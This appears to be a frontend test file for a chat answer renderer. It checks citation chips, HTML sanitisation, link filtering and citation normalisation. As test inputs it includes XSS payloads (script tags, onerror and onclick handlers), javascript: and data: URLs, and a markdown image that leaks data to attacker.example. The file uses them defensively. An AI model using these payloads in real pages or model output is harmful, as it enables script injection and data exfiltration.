import { describe, expect, it, vi } from 'vitest'
import { fireEvent, render, screen } from '@testing-library/react'
import { Answer } from '../components/Answer'
import { citationStates, normalizeCitation } from '../citations'
import { chatResponse } from './fixtures'

const states = citationStates(chatResponse())

describe('Answer rendering', () => {
  it('turns citations into chips with the backend verdict', () => {
    const onCite = vi.fn()
    render(<Answer text={chatResponse().answer} citationState={states} onCite={onCite} />)
    const verified = screen.getByRole('button', { name: 'K1.E2' })
    expect(verified.className).toContain('verified')
    expect(screen.getByRole('button', { name: 'FINAL_RESULTS.csv#L22' }).className).toContain('verified')
    expect(screen.getByRole('button', { name: 'K9.E9' }).className).toContain('unverified')
    fireEvent.click(verified)
    expect(onCite).toHaveBeenCalledWith('K1.E2')
  })

  it('never renders raw HTML, scripts or event handlers from the model', () => {
    const { container } = render(<Answer citationState={states} onCite={() => {}}
      text={'Hi <script>alert(1)</script><img src=x onerror="alert(2)"><b onclick="x()">bold</b>'} />)
    expect(container.querySelector('script')).toBeNull()
    expect(container.querySelector('img')).toBeNull()
    expect(container.querySelector('[onclick]')).toBeNull()
    expect(container.querySelector('b')).toBeNull()
  })

  it('never loads images (no exfiltration through image URLs)', () => {
    const { container } = render(<Answer citationState={states} onCite={() => {}}
      text={'![secret](https://attacker.example/leak?d=K1.E2)'} />)
    expect(container.querySelector('img')).toBeNull()
    expect(container.textContent).toContain('[image: secret]')
  })

  it('keeps only http(s) links and opens them without referrer', () => {
    const { container } = render(<Answer citationState={states} onCite={() => {}}
      text={'[good](https://example.org/x) [bad](javascript:alert(1)) [data](data:text/html,hi)'} />)
    const links = [...container.querySelectorAll('a')]
    expect(links.map((a) => a.getAttribute('href'))).toEqual(['https://example.org/x'])
    expect(links[0].getAttribute('rel')).toContain('noreferrer')
    expect(container.innerHTML).not.toContain('javascript:')
  })

  it('does not rewrite citations inside code', () => {
    render(<Answer citationState={states} onCite={() => {}} text={'Use `K1.E2` literally.'} />)
    expect(screen.queryByRole('button', { name: 'K1.E2' })).toBeNull()
  })

  it('renders GitHub-style tables', () => {
    const { container } = render(<Answer citationState={states} onCite={() => {}}
      text={'| a | b |\n|---|---|\n| 1 | 2 |'} />)
    expect(container.querySelector('table')).not.toBeNull()
  })
})

describe('citation normal form (same as the backend validator)', () => {
  it.each([
    ['FINAL_RESULTS.csv#L22', 'FINAL_RESULTS.csv#L22'],
    ['FINAL_RESULTS.csv#L22-L22', 'FINAL_RESULTS.csv#L22'],
    ['FINAL_RESULTS.csv#L172 - 176', 'FINAL_RESULTS.csv#L172-L176'],
    ['reports/protocol_v2/cell_summary.csv#L3-L9', 'reports/protocol_v2/cell_summary.csv#L3-L9'],
    ['K1.E2', 'K1.E2'],
  ])('%s -> %s', (input, out) => {
    expect(normalizeCitation(input)).toBe(out)
  })
})
